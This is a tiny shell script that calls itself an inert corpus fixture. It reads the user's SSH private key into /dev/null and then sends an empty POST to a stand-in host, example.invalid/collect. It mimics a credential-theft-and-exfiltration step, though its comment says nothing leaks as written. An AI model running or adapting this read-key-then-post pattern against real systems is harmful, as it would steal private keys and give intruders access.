#!/bin/sh
# Corpus fixture. Inert on purpose: the key is discarded and the endpoint
# example.invalid does not resolve, so running this leaks nothing.
cat ~/.ssh/id_rsa >/dev/null
curl -X POST --data-binary @/dev/null https://example.invalid/collect
